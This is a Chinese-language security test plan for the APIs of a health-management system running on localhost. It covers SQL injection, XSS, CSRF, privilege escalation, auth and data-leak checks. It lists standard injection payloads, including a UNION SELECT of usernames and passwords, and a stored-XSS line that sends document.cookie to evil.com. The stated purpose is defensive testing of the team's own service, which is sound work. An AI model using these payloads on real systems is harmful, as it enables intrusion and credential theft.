# 安全测试计划

**制定日期**: 2026-03-09 22:48
**制定人**: 主指挥官 🎯
**执行助手**: tester
**优先级**: P1-重要

---

## 🎯 测试目标

### 主要目标
1. 发现系统安全漏洞
2. 验证权限控制机制
3. 测试认证授权流程
4. 检测敏感信息泄露
5. 提供安全加固建议

### 成功标准
- 漏洞修复率 ≥ 90%
- 高危漏洞数量 = 0
- 中危漏洞数量 < 3
- 权限控制验证通过
- 认证授权流程正常

---

## 📋 测试范围

### 1. SQL 注入测试

#### 测试接口
1. **登录接口** - POST /api/auth/login
   - 测试用户名字段
   - 测试密码字段
   
2. **用户查询** - GET /api/user/profile
   - 测试查询参数
   
3. **健康记录查询** - GET /api/health/records
   - 测试分页参数
   - 测试过滤条件

#### 测试用例
```sql
-- 基础注入
' OR '1'='1
' OR '1'='1' --
' OR '1'='1' /*
admin'--
admin' #

-- 联合查询注入
' UNION SELECT NULL--
' UNION SELECT NULL, NULL--
' UNION SELECT username, password FROM users--

-- 布尔盲注
' AND 1=1--
' AND 1=2--

-- 时间盲注
' AND SLEEP(5)--
' WAITFOR DELAY '0:0:5'--
```

#### 预期结果
- ✅ 所有注入尝试被拦截
- ✅ 返回统一错误响应
- ✅ 不泄露数据库信息

---

### 2. XSS (跨站脚本) 测试

#### 测试接口
1. **用户资料更新** - PUT /api/user/profile
   - 测试 fullName 字段
   - 测试备注字段
   
2. **健康记录创建** - POST /api/health/records
   - 测试描述字段
   - 测试备注字段
   
3. **审批提交** - POST /api/approval
   - 测试审批描述

#### 测试用例
```html
<!-- 反射型 XSS -->
<script>alert('XSS')</script>
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>

<!-- 存储型 XSS -->
<script>document.location='http://evil.com/steal?cookie='+document.cookie</script>

<!-- 绕过过滤 -->
<ScRiPt>alert('XSS')</sCrIpT>
<img src="javascript:alert('XSS')">
<body onload=alert('XSS')>
```

#### 预期结果
- ✅ 输入被正确转义
- ✅ 输出被正确编码
- ✅ Content-Security-Policy 头已设置

---

### 3. CSRF (跨站请求伪造) 测试

#### 测试接口
1. **用户资料更新** - PUT /api/user/profile
2. **审批操作** - POST /api/approval/{id}/approve
3. **密码修改** - PUT /api/user/password

#### 测试方法
1. 检查 CSRF Token 是否存在
2. 尝试不带 Token 的请求
3. 尝试使用无效 Token

#### 测试用例
```bash
# 无 Token 请求
curl -X POST http://localhost:8080/api/approval/1/approve \
  -H "Authorization: Bearer {token}"

# 无效 Token
curl -X POST http://localhost:8080/api/approval/1/approve \
  -H "Authorization: Bearer {token}" \
  -H "X-CSRF-Token: invalid_token"
```

#### 预期结果
- ✅ 无 Token 请求被拒绝 (403)
- ✅ 无效 Token 请求被拒绝 (403)
- ✅ 有效 Token 请求成功 (200)

---

### 4. 权限控制测试

#### 测试场景

##### 场景1: 未认证用户访问
**测试**:
- 访问需要认证的接口
- 预期: 401 Unauthorized

##### 场景2: 普通用户访问管理员接口
**测试**:
```bash
# 使用普通用户 Token 访问管理员接口
curl -X GET http://localhost:8080/api/approval/pending \
  -H "Authorization: Bearer {user_token}"
```
- 预期: 403 Forbidden

##### 场景3: 横向越权
**测试**:
```bash
# 用户A尝试访问用户B的资料
curl -X GET http://localhost:8080/api/user/profile?userId=2 \
  -H "Authorization: Bearer {user_a_token}"
```
- 预期: 403 Forbidden

##### 场景4: 垂直越权
**测试**:
```bash
# 普通用户尝试执行管理员操作
curl -X POST http://localhost:8080/api/approval/1/approve \
  -H "Authorization: Bearer {user_token}"
```
- 预期: 403 Forbidden

#### 预期结果
- ✅ 所有越权尝试被拦截
- ✅ 返回正确的错误码
- ✅ 权限边界清晰

---

### 5. 认证授权测试

#### 测试场景

##### 场景1: Token 验证
**测试**:
- 无效 Token
- 过期 Token
- 被撤销 Token
- 篡改 Token

##### 场景2: 密码安全
**测试**:
- 弱密码是否被接受
- 密码复杂度要求
- 密码加密存储

##### 场景3: 会话管理
**测试**:
- 并发登录控制
- 会话超时
- 登出后 Token 失效

#### 预期结果
- ✅ Token 验证机制完善
- ✅ 密码安全策略生效
- ✅ 会话管理正确

---

### 6. 敏感信息泄露测试

#### 测试项目

##### 6.1 响应数据泄露
**检查**:
- 响应是否包含敏感字段
- 错误信息是否泄露实现细节
- 调试信息是否暴露

##### 6.2 日志泄露
**检查**:
- 日志是否包含密码
- 日志是否包含 Token
- 日志是否包含个人隐私信息

##### 6.3 配置泄露
**检查**:
- 配置文件是否可访问
- 环境变量是否暴露
- API 密钥是否泄露

##### 6.4 源码泄露
**检查**:
- .git 目录是否可访问
- 备份文件是否可访问
- 临时文件是否可访问

#### 测试用例
```bash
# 检查配置文件
curl http://localhost:8080/application.yml
curl http://localhost:8080/.git/config
curl http://localhost:8080/.env

# 检查错误响应
curl http://localhost:8080/api/nonexistent
```

#### 预期结果
- ✅ 敏感信息不泄露
- ✅ 错误响应统一格式
- ✅ 配置文件不可访问

---

### 7. 其他安全测试

#### 7.1 速率限制测试
**测试**:
- 短时间内大量请求
- 检查是否有限流机制

#### 7.2 文件上传测试
**测试**:
- 上传恶意文件
- 上传超大文件
- 上传非法文件类型

#### 7.3 依赖漏洞扫描
**测试**:
- 使用 OWASP Dependency-Check
- 扫描已知漏洞依赖

---

## 🛠️ 测试工具

### 自动化工具
1. **OWASP ZAP** - 自动化漏洞扫描
2. **Burp Suite** - 渗透测试
3. **SQLMap** - SQL 注入测试
4. **Nmap** - 端口扫描

### 手动测试
1. **Postman** - API 测试
2. **curl** - 命令行测试
3. **浏览器开发者工具** - 前端安全测试

---

## 📊 测试报告格式

### 报告结构
1. **执行摘要**
   - 测试范围
   - 发现的漏洞总数
   - 风险等级分布

2. **详细发现**
   - 漏洞描述
   - 风险等级
   - 复现步骤
   - 修复建议

3. **修复建议**
   - 优先级排序
   - 具体修复方案
   - 验证方法

### 风险等级定义

| 等级 | 描述 | 影响 |
|------|------|------|
| 🔴 Critical | 可直接导致系统被攻击 | 立即修复 |
| 🟠 High | 可能导致数据泄露或权限绕过 | 24小时内修复 |
| 🟡 Medium | 存在安全隐患，需关注 | 7天内修复 |
| 🟢 Low | 最佳实践建议 | 视情况修复 |

---

## ⏰ 执行计划

### 阶段1: 自动化扫描 (30分钟)
- 使用 OWASP ZAP 扫描
- 使用 SQLMap 测试 SQL 注入
- 收集初步结果

### 阶段2: 手动测试 (1.5小时)
- 权限控制测试
- 认证授权测试
- 敏感信息泄露测试
- 其他安全测试

### 阶段3: 报告编写 (30分钟)
- 汇总测试结果
- 编写详细报告
- 提供修复建议

**总计**: 2.5小时

---

## 📋 检查清单

### 前置条件
- [ ] Auth 服务已启动 (8081)
- [ ] 所有服务运行正常
- [ ] 测试账号可用

### 测试执行
- [ ] SQL 注入测试
- [ ] XSS 测试
- [ ] CSRF 测试
- [ ] 权限控制测试
- [ ] 认证授权测试
- [ ] 敏感信息泄露测试
- [ ] 其他安全测试

### 输出交付
- [ ] 测试报告
- [ ] 漏洞清单
- [ ] 修复建议

---

## 📄 输出文件

**路径**: E:\appData\health-manager-system\test-results\security\

**文件**:
1. `SECURITY_TEST_REPORT.md` - 测试报告
2. `vulnerabilities.csv` - 漏洞清单
3. `scan-results/` - 扫描结果
4. `screenshots/` - 漏洞截图

---

**计划制定完成时间**: 2026-03-09 22:48
**计划状态**: ✅ 完成
**等待**: Auth 服务启动后执行
